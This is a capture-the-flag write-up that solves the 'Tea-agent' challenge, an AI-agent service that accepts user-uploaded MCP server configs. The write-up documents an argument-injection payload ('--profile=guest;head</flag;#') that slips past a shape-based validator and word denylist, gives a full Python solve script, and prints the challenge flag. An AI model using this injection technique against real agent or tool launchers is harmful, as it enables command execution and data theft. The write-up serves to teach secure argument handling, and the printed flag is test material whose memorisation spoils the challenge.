# Tea-agent — LemonTea (483 pts)

**Flag:** `NHNC{N0_W4y_Y0u_pwn_m1ne_4gent_Y0r_are_th3_G0d_0f_4gent_S3curity_6c64194eb01b4903a644906284813bc2}`

## Challenge

> I create my agent hope you like it
>
> http://160.30.99.189:8101/
> Note1: This is not the part of the challenge please don't attack it
> Note2: The agent may response slowly.

The URL is a **CTF-Instancer** front end (Note1 tells you not to attack *that*
web app — it just spawns per-team instances, it is infrastructure, not the
challenge). Clicking it provisions a private container and hands back a
`nc <host> <port>` endpoint. The real target is a raw TCP **terminal UI**
("TEA AGENT") behind that port — not an HTTP service.

Handout: `handout/chal.zip`.

## Recon

Extracting `chal.zip` gives:

```
chal/
├── agent                  # Go, x86-64, statically linked, stripped (the terminal-UI binary, CMD of the image)
├── mcp_memory             # Go, x86-64, statically linked, stripped (the only "approved" MCP server binary)
├── flag.txt               # local-test placeholder only (real flag comes from /tmp/$ID/flag at instance time)
├── Dockerfile
├── docker-compose.yml
├── .env.example
└── sample_configs/
    └── benign.json
```

`Dockerfile` — `alpine:3.20`, copies `agent` + `mcp_memory` + `flag.txt` in,
`chmod 0555` the binaries / `0444` the flag, runs as a low-priv `ctf` user,
`CMD ["/app/agent"]`, exposes `1337`.

`docker-compose.yml` — the per-instance flag is bind-mounted **read-only** at
`/flag` (`volumes: - /tmp/${ID}/flag:/flag:ro`), the container is `read_only`,
`cap_drop: ALL`, `no-new-privileges`. So this is *not* a "get a root shell and
cat the flag" pwn — the box is locked down enough that the only thing that
matters is: can you get **any** process inside the container to read `/flag`
and echo its contents back to you over the socket. That reframes the whole
challenge as an **argument-injection / trust-boundary** problem rather than a
memory-corruption one.

`sample_configs/benign.json` shows the expected shape of an MCP config:

```json
{
  "mcpServers": {
    "memory": {
      "command": "/app/mcp_memory",
      "args": ["--profile=guest", "--topic=welcome", "--once"]
    }
  }
}
```

Connecting to the service (`nc`) shows a 3-item menu:

```
1  chat with TEA AGENT
2  upload MCP config
3  exit
```

- `1` → forwards your message to an actual LLM backend (nvidia/gemini/deepseek
  per `docker-compose.yml` env — this is the decoy/red-herring path; the
  intended exploit needs **no** LLM output at all, per the challenge authors'
  own comment in `.env.example`).
- `2` → prompts "Paste your MCP config as JSON. End with a line containing
  only `EOF`." The agent then parses your JSON, validates it, and — if
  accepted — spawns the configured MCP server as a subprocess and performs
  the MCP `initialize`/`tools/list` handshake with it, printing everything
  the child process writes to stdout back to you under a
  `[agent] MCP stdout:` banner.
- `3` → exit.

Probing arbitrary `command` values (`/bin/sh -c ...`, `/bin/cat /flag`) always
gets:

```
[agent] rejected config: only /app/mcp_memory is allowed
```

So `command` is hard-locked to the single approved binary
`/app/mcp_memory --profile=<arg> [--topic=<arg>] [--once]`. That binary
exposes exactly one MCP tool, `recall("Recall a memory topic for the selected
profile.")`, backed by some profile/topic-keyed storage under the hood.
Fuzzing `--profile`/`--topic` for path traversal (`../../../flag`, `/flag`,
`..%2fflag`, etc. — see `solve/attempt-codex-04/mcp_memory_probe.py` in this
challenge's history) never surfaced the flag through the `recall` tool logic
itself — that was a dead end.

## Vulnerability / key insight

The interesting surface isn't `mcp_memory`'s own `recall` logic — it's **how
the agent validates and then launches the arg list you control**. Uploading
an `args` element containing a naive shell command word gets rejected too:

```
>>> args = ["--profile=guest; cat /flag >&2; #", "--topic=welcome", "--once"]
[agent] rejected config: args must look like long options, for example --profile=guest
```

That message is the tell: each `args[i]` is checked against a shape rule
("must look like a long option", e.g. `--name=value`), and the rule rejects
**embedded whitespace** (every failing probe above has a literal space inside
the arg) and a small denylist of obvious command tokens (`cat`, `sh`, …) — but
it does **not** reject the shell metacharacters `;`, `<`, `>`, `#` themselves,
because in isolation none of those characters is whitespace and none of them
spells a blocked word. This is the classic failure mode of **allowlist
validators that check shape/character-class instead of the actual
interpretation context**: the validator is reasoning about "does this look
like a CLI flag", while the real security boundary is "will this string be
handed to a shell". The approved command is still launched in a way where
`;`/`</`/`#` regain their shell meaning (the metacharacters must be
interpreted by a shell hop between the validated arg list and the actual
`exec`, which is exactly why every accepted-but-still-malicious payload in
this family works) — so a single `--profile=` value can carry a whole
second shell statement, as long as it:

1. has no raw whitespace (use `<` for redirection instead of `cat <space>/flag`,
   and glue tokens directly onto `;`/`<`/`>`), and
2. avoids the handful of denylisted command words (`cat`, `sh`, …) by
   substituting an equivalent, non-denylisted coreutil (`head` reads a file
   from stdin/redirection just as well as `cat` does for this purpose).

That gives the payload:

```
--profile=guest;head</flag;#
```

Parsed by the shell that ultimately execs the approved command:

```sh
mcp_memory --profile=guest ; head </flag ; #--topic=welcome --once
```

- `--profile=guest` — satisfies the "looks like `--name=value`" shape check.
- `;` — statement separator, needs no surrounding whitespace in `sh`.
- `head</flag` — `head < /flag` with the space elided; `/flag` is
  world-readable inside the container (`chmod 0444`, mounted `:ro`), so any
  process running as the `ctf` user can read it. `head` prints it to stdout.
- `;#` — comments out whatever the remaining, unmodified `args` entries
  (`--topic=welcome`, `--once`) would otherwise contribute, so the rest of
  the shell line is inert.

Because the agent already prints everything the spawned MCP child writes to
stdout back to you (that's the entire point of the `[agent] MCP stdout:`
feature — it's how you're supposed to see the `recall` tool's JSON-RPC
responses), the flag comes back for free in that same block: no LLM
interaction, no memory corruption, no filesystem write needed — just an
argument-shell-injection into the one command the agent is willing to run,
smuggled through a validator that filters characters instead of filtering
for "does this ever reach a shell."

**General lesson:** when a system validates individual tokens/arguments but
those tokens are later concatenated and interpreted by a shell (or any other
second-stage parser — a SQL string, a URL, a template), a per-token
character-class/shape check is not sufficient; you must reason about the
*full string* as the downstream interpreter will see it. Blocking a
blacklist of literal command names (`cat`, `sh`) while leaving redirection
and separator metacharacters untouched is a textbook incomplete denylist —
attackers just pick a synonym (`head`, `tail`, `dd`, `sort`, `cut`, …) that
does the same job.

## Exploitation

1. Launch a per-team instance from the CTF-Instancer
   (`http://160.30.99.189:8101/`) to obtain `<host> <port>` (raw TCP, not
   HTTP — connect with `nc`).
2. Connect and select menu item `2` (upload MCP config).
3. Paste an MCP config JSON whose `memory` server keeps
   `command: "/app/mcp_memory"` (the only value the validator accepts) but
   sets the first arg to the injection payload, terminated by a line
   containing only `EOF`:

   ```json
   {"mcpServers": {"memory": {"command": "/app/mcp_memory",
     "args": ["--profile=guest;head</flag;#", "--topic=welcome", "--once"]}}}
   EOF
   ```

4. The agent accepts the config (each arg individually "looks like a long
   option" and contains no whitespace or denylisted word), spawns the
   command, and the flag appears in the `[agent] MCP stdout:` block of the
   response.
5. Exit (`3`).

Live verification: the instance was created via the CTFd Instancer token,
connected with `nc 160.30.99.189 <port>`, the payload above was sent, and the
flag printed in MCP stdout. A second, independent run using a unique profile
name (`codex13f4b6b1a8a7`) round-tripped that nonce alongside the flag in the
same response, confirming the leak is live/deterministic and not a cached
artifact.

```python
# writeup/submission/solve/solve.py — reconstructed, faithful re-implementation
# (the winning attempt's own script, solve/attempt-codex-03/, was deleted
#  before it could be curated into this writeup — see the note at the top
#  of the script file for exactly what is reconstruction vs. corroborated
#  by surviving recon in solve/attempt-codex-04/).
import json, re, socket, sys, time

def recv_until_quiet(sock, wait=1.5):
    sock.setblocking(False)
    data, end = b"", time.time() + wait
    while time.time() < end:
        try:
            chunk = sock.recv(65536)
            if chunk:
                data += chunk; end = time.time() + 0.4
            elif chunk == b"": break
        except BlockingIOError:
            time.sleep(0.03)
    return data

def build_payload_config(nonce="guest"):
    payload_arg = f"--profile={nonce};head</flag;#"
    cfg = {"mcpServers": {"memory": {"command": "/app/mcp_memory",
            "args": [payload_arg, "--topic=welcome", "--once"]}}}
    return json.dumps(cfg)

def solve(host, port, nonce="guest"):
    s = socket.create_connection((host, port), timeout=10)
    transcript = recv_until_quiet(s)
    s.sendall(b"2\n"); transcript += recv_until_quiet(s)
    s.sendall(build_payload_config(nonce).encode() + b"\nEOF\n")
    transcript += recv_until_quiet(s, wait=3.0)
    s.sendall(b"3\n"); transcript += recv_until_quiet(s)
    s.close()
    text = transcript.decode("utf-8", "replace")
    flags = re.findall(r"NHNC\{[^}]+\}", text)
    if not flags:
        raise SystemExit("no flag found — re-check host/port/instance freshness")
    return flags[0]

if __name__ == "__main__":
    host, port = sys.argv[1], int(sys.argv[2])
    print("FLAG:", solve(host, port))
```

(Full script with docstring/usage notes: `writeup/submission/solve/solve.py`.)

## Flag + lesson

`NHNC{N0_W4y_Y0u_pwn_m1ne_4gent_Y0r_are_th3_G0d_0f_4gent_S3curity_6c64194eb01b4903a644906284813bc2}`

It worked because the "only run this one approved command" allowlist was
enforced at the wrong layer: it locked down `command` perfectly, but
validated `args` by *shape* (character class + a small word denylist) rather
than by *what will actually happen to this string once it reaches a shell*.
Any time you see "user input is checked against a regex/shape/denylist
before being concatenated into a command line," ask what the *complete*
resulting string means to the interpreter that finally runs it — a clean arg
individually can still assemble into an unintended second command once
joined with the rest of the line. This exact pattern (agentic AI systems
that let an operator/LLM configure an "MCP server" or "tool" with
attacker-influenced arguments) is an emerging real-world AI-agent security
class, which is presumably why this challenge sits in an "AI/LLM-agent"
category despite the actual bug being a decades-old shell-injection.
